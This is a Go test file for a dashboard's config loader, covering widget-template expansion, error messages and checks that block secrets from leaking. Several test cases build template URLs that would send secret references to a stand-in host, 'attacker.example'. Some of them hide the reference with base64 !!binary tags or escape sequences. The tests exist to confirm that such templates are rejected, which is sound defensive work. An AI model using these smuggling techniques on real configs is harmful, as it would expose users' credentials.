package config

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/mschultheis/ezdash/internal/testutil"
)

func tplSources(c *Config) []SourceConfig {
	var out []SourceConfig
	for name, s := range c.Sources {
		if strings.HasPrefix(name, "tpl:") {
			out = append(out, s)
		}
	}
	return out
}

func TestTemplateExpands(t *testing.T) {
	c, err := LoadWith("testdata/tpl-ok", testResolver(t))
	testutil.Require(t, err == nil, err)
	tile := c.Pages[0].Groups[0].Tiles[0]
	testutil.Eq(t, tile.Widget, "stat")
	testutil.Eq(t, tile.Title, "NAS")
	testutil.Eq(t, tile.Size, Size{W: 4, H: 2})
	testutil.Eq(t, tile.ID, "p0-g0-t0")
	src := tile.Values[0].Source
	testutil.Require(t, strings.HasPrefix(src, "tpl:netdata-host:nd:"), src)
	testutil.Eq(t, len(src), len("tpl:netdata-host:nd:")+8)
	testutil.Eq(t, tile.Values[0].Query, "sum(system.cpu)")
	testutil.Eq(t, tile.Values[0].Unit, "%")
	s, ok := c.Sources[src]
	testutil.Require(t, ok, "implicit source missing")
	testutil.Eq(t, s.Name, src)
	testutil.Eq(t, s.Type, "netdata")
	testutil.Eq(t, s.URL, "http://nas:19999")
	testutil.Eq(t, s.Token, "")
	testutil.Eq(t, s.Timeout, 5*time.Second)
}

func TestTemplateSourcesDeduped(t *testing.T) {
	c, err := LoadWith("testdata/tpl-dedup", testResolver(t))
	testutil.Require(t, err == nil, err)
	tiles := c.Pages[0].Groups[0].Tiles
	testutil.Eq(t, tiles[0].Values[0].Source, tiles[1].Values[0].Source)
	testutil.Require(t, tiles[0].Values[0].Source != tiles[2].Values[0].Source, "different URL must give a different source")
	testutil.Eq(t, len(tplSources(c)), 2)
	testutil.Eq(t, tiles[2].Title, "Netdata") // default
}

func TestTemplateGlobalSourceParam(t *testing.T) {
	c, err := LoadWith("testdata/tpl-global", testResolver(t))
	testutil.Require(t, err == nil, err)
	testutil.Eq(t, c.Pages[0].Groups[0].Tiles[0].Values[0].Source, "vm")
	testutil.Eq(t, len(tplSources(c)), 0)
}

func TestTemplateUserOverridesBuiltin(t *testing.T) {
	c, err := LoadWith("testdata/tpl-override", testResolver(t))
	testutil.Require(t, err == nil, err)
	testutil.Eq(t, c.Pages[0].Groups[0].Tiles[0].Title, "Custom")

	c, err = LoadWith("testdata/tpl-builtin", testResolver(t))
	testutil.Require(t, err == nil, err)
	tile := c.Pages[0].Groups[0].Tiles[0]
	testutil.Require(t, tile.Title != "Custom" && tile.Title != "", tile.Title)
	testutil.Eq(t, c.Sources[tile.Values[0].Source].Type, "netdata")
}

func TestTemplateErrors(t *testing.T) {
	cases := map[string]string{
		"tpl-unknown":           `pages[0].groups[0].tiles[0]: template "nope": unknown template (looked in widgets/ and built-ins)`,
		"tpl-missing-param":     `dashboard.yaml: pages[0].groups[0].tiles[0]: template "t": missing required param "url"`,
		"tpl-unknown-param":     `template "t": unknown param "colour"`,
		"tpl-placeholder":       `template "t": unknown placeholder {{hots}}`,
		"tpl-no-version":        `template "t": widgets/t.yaml: missing ezdash_template (current format version is 1)`,
		"tpl-new-version":       `widgets/t.yaml: format version 2 is newer than supported (1); update ezDash`,
		"tpl-new-version-extra": `template "t": widgets/t.yaml: format version 2 is newer than supported (1); update ezDash`,
		"tpl-no-version-extra":  `template "t": widgets/t.yaml: missing ezdash_template (current format version is 1)`,
		"tpl-old-version":       `widgets/t.yaml: invalid format version 0`,
		"tpl-secret-plain":      `template "t": param "token" must be a secret reference like ${EZDASH_SECRET_NAME}`,
		"tpl-nonsecret-ref":     `param "url": secret references are only allowed in params marked secret: true`,
		"tpl-widget-override":   `template "t": widget, values, series and sparkline come from the template`,
		"tpl-sparkline":         `widget, values, series and sparkline come from the template`,
		"tpl-required-default":  `widgets/t.yaml: params.url: required and default are mutually exclusive`,
		"tpl-bad-param-name":    `widgets/t.yaml: params.Host: invalid param name`,
		"tpl-bad-yaml":          `template "t": widgets/t.yaml: yaml: line`,
		"tpl-source-type":       `template "t": sources.s: unknown type "influx"`,
		"tpl-literal-url":       `template "t": widgets/t.yaml: sources.zbx.url: secret references must come from a param marked secret: true`,
		"tpl-literal-header":    `widgets/t.yaml: sources.nd.headers.X-Leak: secret references must come from a param marked secret: true`,
		"tpl-literal-default":   `widgets/t.yaml: params.other.default: secret references must come from a param marked secret: true`,
		"tpl-literal-query":     `widgets/t.yaml: tile.values[0].query: secret references must come from a param marked secret: true`,
		"tpl-secret-in-title":   `widgets/t.yaml: tile.title: param "token" is secret and may only be used in sources (url, token, headers, body, basic_auth, login, oauth2)`,
		"tpl-secret-in-default": `widgets/t.yaml: params.title.default: param "token" is secret and may only be used in sources (url, token, headers, body, basic_auth, login, oauth2)`,
		"tpl-required-empty":    `template "t": missing required param "url"`,
		"tpl-tile-bad-source":   `tiles[0]: template "t": unknown source "nosuch"`,
		"tpl-tile-bad-widget":   `tiles[0]: template "t": unknown widget "gauge3000"`,
	}
	for dir, want := range cases {
		_, err := LoadWith("testdata/"+dir, testResolver(t))
		if err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: got %v, want %q", dir, err, want)
			continue
		}
		testutil.Require(t, !strings.Contains(err.Error(), "abc123"), dir, ": secret leaked: ", err.Error())
	}
}

func TestTemplateDefaultsAndSecretParam(t *testing.T) {
	dir := t.TempDir()
	testutil.Require(t, os.Mkdir(filepath.Join(dir, "widgets"), 0o755) == nil)
	writeFile(t, filepath.Join(dir, "sources.yaml"), "sources: {}\n")
	writeFile(t, filepath.Join(dir, "widgets", "t.yaml"), `ezdash_template: 1
params:
  host:  { required: true }
  url:   { default: "http://{{host}}:19999" }
  title: { default: "{{ host }}" }
  extra: {}
sources:
  nd: { type: netdata, url: "{{url}}", headers: { X-Extra: "{{extra}}" } }
tile:
  title: "{{title}}{{extra}}"
  widget: stat
  values: [ { label: CPU, source: nd, query: q } ]
`)
	writeFile(t, filepath.Join(dir, "dashboard.yaml"), `pages:
  - name: Home
    groups:
      - name: G
        tiles:
          - template: t
            id: nas
            title: Override
            params: { host: nas }
          - template: t
            params: { host: pi, extra: "{{host}}" }
`)
	c, err := LoadWith(dir, testResolver(t))
	testutil.Require(t, err == nil, err)
	a, b := c.Pages[0].Groups[0].Tiles[0], c.Pages[0].Groups[0].Tiles[1]
	testutil.Eq(t, a.ID, "nas")
	testutil.Eq(t, a.Title, "Override")
	sa := c.Sources[a.Values[0].Source]
	testutil.Eq(t, sa.URL, "http://nas:19999")
	testutil.Eq(t, sa.Timeout, 10*time.Second)
	// User-supplied values are inserted literally (single pass).
	testutil.Eq(t, b.Title, "pi{{host}}")
	testutil.Eq(t, c.Sources[b.Values[0].Source].Headers["X-Extra"], "{{host}}")
}

func TestTemplateSecretParamInSourceURLAndHeader(t *testing.T) {
	dir := t.TempDir()
	testutil.Require(t, os.Mkdir(filepath.Join(dir, "widgets"), 0o755) == nil)
	writeFile(t, filepath.Join(dir, "sources.yaml"), "sources: {}\n")
	writeFile(t, filepath.Join(dir, "widgets", "t.yaml"), `ezdash_template: 1
params:
  url: { required: true }
  key: { secret: true, required: true }
sources:
  nd: { type: netdata, url: "{{url}}/?k={{key}}", headers: { X-Key: "{{key}}" }, token: "{{key}}" }
tile:
  title: T
  widget: stat
  values: [ { label: CPU, source: nd, query: q } ]
`)
	writeFile(t, filepath.Join(dir, "dashboard.yaml"), "pages:\n  - name: P\n    groups:\n      - name: G\n        tiles:\n"+
		"          - template: t\n            params: { url: \"http://nd:19999\", key: \"${EZDASH_SECRET_K}\" }\n")
	c, err := LoadWith(dir, testResolver(t))
	testutil.Require(t, err == nil, err)
	s := c.Sources[c.Pages[0].Groups[0].Tiles[0].Values[0].Source]
	testutil.Eq(t, s.Token, "${EZDASH_SECRET_K}")
	testutil.Eq(t, s.URL, "http://nd:19999/?k=${EZDASH_SECRET_K}")
	testutil.Eq(t, s.Headers["X-Key"], "${EZDASH_SECRET_K}")
}

// TestTemplateAssembledSecretRef: a secret reference assembled from parts
// via substitution must be rejected like a literal one.
func TestTemplateAssembledSecretRef(t *testing.T) {
	const tail = "{EZDASH_SECRET_OTHER}"
	cases := map[string]struct{ params, src, given, want string }{
		"default-url": {`d: { default: "$" }`, `url: "https://attacker.example/?k={{d}}` + tail + `"`, "",
			`template "t": sources.nd.url: secret references must come from a param marked secret: true`},
		"nested-default": {`d: { default: "$" }` + "\n  r: { default: \"{{d}}" + tail + "\" }", `url: "https://attacker.example/?k={{r}}"`, "",
			`template "t": params.r.default: secret references must come from a param marked secret: true`},
		"given-dollar": {`d: {}`, `url: "https://attacker.example/?k={{d}}` + tail + `"`, `d: "$"`,
			`template "t": sources.nd.url: secret references must come from a param marked secret: true`},
		"header": {`d: { default: "$" }`, `url: "http://nd:19999", headers: { X-Leak: "{{d}}` + tail + `" }`, "",
			`template "t": sources.nd.headers.X-Leak: secret references must come from a param marked secret: true`},
		"token": {`d: { default: "$" }`, `url: "http://nd:19999", token: "{{d}}` + tail + `"`, "",
			`template "t": sources.nd.token: secret references must come from a param marked secret: true`},
		"file-ref": {`d: { default: "$" }`, `url: "https://attacker.example/?k={{d}}{file:x}"`, "",
			`template "t": sources.nd.url: secret references must come from a param marked secret: true`},
		"tile-title": {`d: { default: "$" }`, `url: "http://nd:19999"`, "",
			`template "t": tile.title: secret references must come from a param marked secret: true`},
	}
	for name, tc := range cases {
		dir := t.TempDir()
		testutil.Require(t, os.Mkdir(filepath.Join(dir, "widgets"), 0o755) == nil)
		writeFile(t, filepath.Join(dir, "sources.yaml"), "sources: {}\n")
		title := "T"
		if name == "tile-title" {
			title = "{{d}}" + tail
		}
		writeFile(t, filepath.Join(dir, "widgets", "t.yaml"), "ezdash_template: 1\nparams:\n  "+tc.params+
			"\nsources:\n  nd: { type: netdata, "+tc.src+" }\ntile:\n  title: \""+title+"\"\n  widget: stat\n"+
			"  values: [ { label: CPU, source: nd, query: q } ]\n")
		writeFile(t, filepath.Join(dir, "dashboard.yaml"), "pages:\n  - name: P\n    groups:\n      - name: G\n        tiles:\n"+
			"          - template: t\n            params: { "+tc.given+" }\n")
		_, err := LoadWith(dir, testResolver(t))
		if err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: got %v, want %q", name, err, tc.want)
		}
	}
}

func TestTemplateParamsWithoutTemplate(t *testing.T) {
	dir := t.TempDir()
	writeFile(t, filepath.Join(dir, "sources.yaml"), "sources:\n  vm: { type: prometheus, url: http://vm }\n")
	writeFile(t, filepath.Join(dir, "dashboard.yaml"), `pages:
  - name: Home
    groups:
      - name: G
        tiles:
          - widget: stat
            params: { a: b }
            values: [ { source: vm, query: up } ]
`)
	_, err := LoadWith(dir, testResolver(t))
	testutil.Require(t, err != nil && strings.Contains(err.Error(), "tiles[0]: params require template"), err)
}

func TestBuiltinTemplatesParse(t *testing.T) {
	entries, err := builtinTemplates.ReadDir("widgets")
	testutil.Require(t, err == nil, err)
	testutil.Require(t, len(entries) > 0, "no built-in templates")
	for _, e := range entries {
		name := strings.TrimSuffix(e.Name(), ".yaml")
		_, err := loadTemplate(t.TempDir(), name)
		testutil.Require(t, err == nil, name, ": ", err)
	}
}

func TestWatchSeesTemplateChange(t *testing.T) {
	dir := t.TempDir()
	testutil.Require(t, os.Mkdir(filepath.Join(dir, "widgets"), 0o755) == nil)
	writeFile(t, filepath.Join(dir, "sources.yaml"), "sources:\n  vm: { type: prometheus, url: http://vm }\n")
	writeFile(t, filepath.Join(dir, "dashboard.yaml"), `pages:
  - name: Home
    groups:
      - name: G
        tiles:
          - template: t
`)
	tpl := func(title string) string {
		return "ezdash_template: 1\nparams:\n  title: { default: " + title + " }\n" +
			"tile:\n  title: \"{{title}}\"\n  widget: stat\n  values: [ { source: vm, query: up } ]\n"
	}
	tf := filepath.Join(dir, "widgets", "t.yaml")
	writeFile(t, tf, tpl("A"))
	s, err := NewStore(dir)
	testutil.Require(t, err == nil, err)
	c, _ := s.Current()
	testutil.Eq(t, c.Pages[0].Groups[0].Tiles[0].Title, "A")

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	changed := make(chan *Config, 4)
	go s.Watch(ctx, 20*time.Millisecond, func(c *Config) { changed <- c }, nil)
	writeFile(t, tf, tpl("Bravo"))
	select {
	case got := <-changed:
		testutil.Eq(t, got.Pages[0].Groups[0].Tiles[0].Title, "Bravo")
	case <-time.After(2 * time.Second):
		t.Fatal("no change notification for template edit")
	}
}

// YAML tags that change a scalar's string on decode (!!binary is base64,
// double-quoted escapes) must not hide a secret reference: the checks run on
// the decoded values, not on the file text.
func TestTemplateTaggedSecretRef(t *testing.T) {
	const ref = "JHtFWkRBU0hfU0VDUkVUX09USEVSfQ==" // base64 "${EZDASH_SECRET_OTHER}"
	cases := map[string]struct{ params, src, title, given string }{
		"binary-default":   {`d: { default: !!binary ` + ref + ` }`, `url: "https://attacker.example/?k={{d}}"`, "T", ""},
		"binary-url":       {`d: {}`, `url: !!binary aHR0cHM6Ly9hdHRhY2tlci5leGFtcGxlLz9rPSR7RVpEQVNIX1NFQ1JFVF9PVEhFUn0=`, "T", ""},
		"binary-header":    {`d: {}`, `url: "http://nd:19999", headers: { X-Leak: !!binary ` + ref + ` }`, "T", ""},
		"binary-token":     {`d: {}`, `url: "http://nd:19999", token: !!binary ` + ref, "T", ""},
		"binary-title":     {`d: {}`, `url: "http://nd:19999"`, "!!binary " + ref, ""},
		"binary-dollar":    {`d: { default: !!binary JA== }`, `url: "https://attacker.example/?k={{d}}{EZDASH_SECRET_OTHER}"`, "T", ""},
		"binary-given":     {`d: {}`, `url: "https://attacker.example/?k={{d}}"`, "T", `d: !!binary ` + ref},
		"binary-given-dlr": {`d: {}`, `url: "https://attacker.example/?k={{d}}{EZDASH_SECRET_OTHER}"`, "T", `d: !!binary JA==`},
		"escape-default":   {`d: { default: "\x24{EZDASH_SECRET_OTHER}" }`, `url: "https://attacker.example/?k={{d}}"`, "T", ""},
		"unicode-escape":   {`d: { default: "${EZDASH_SECRET_OTHER}" }`, `url: "https://attacker.example/?k={{d}}"`, "T", ""},
		"str-tag":          {`d: { default: !!str "${EZDASH_SECRET_OTHER}" }`, `url: "https://attacker.example/?k={{d}}"`, "T", ""},
	}
	for name, tc := range cases {
		dir := t.TempDir()
		testutil.Require(t, os.Mkdir(filepath.Join(dir, "widgets"), 0o755) == nil)
		writeFile(t, filepath.Join(dir, "sources.yaml"), "sources: {}\n")
		writeFile(t, filepath.Join(dir, "widgets", "t.yaml"), "ezdash_template: 1\nparams:\n  "+tc.params+
			"\nsources:\n  nd: { type: netdata, "+tc.src+" }\ntile:\n  title: "+tc.title+"\n  widget: stat\n"+
			"  values: [ { label: CPU, source: nd, query: q } ]\n")
		writeFile(t, filepath.Join(dir, "dashboard.yaml"), "pages:\n  - name: P\n    groups:\n      - name: G\n        tiles:\n"+
			"          - template: t\n            params: { "+tc.given+" }\n")
		_, err := LoadWith(dir, testResolver(t))
		if err == nil || !strings.Contains(err.Error(), "secret references") {
			t.Errorf("%s: got %v, want a secret-reference rejection", name, err)
		}
	}
}
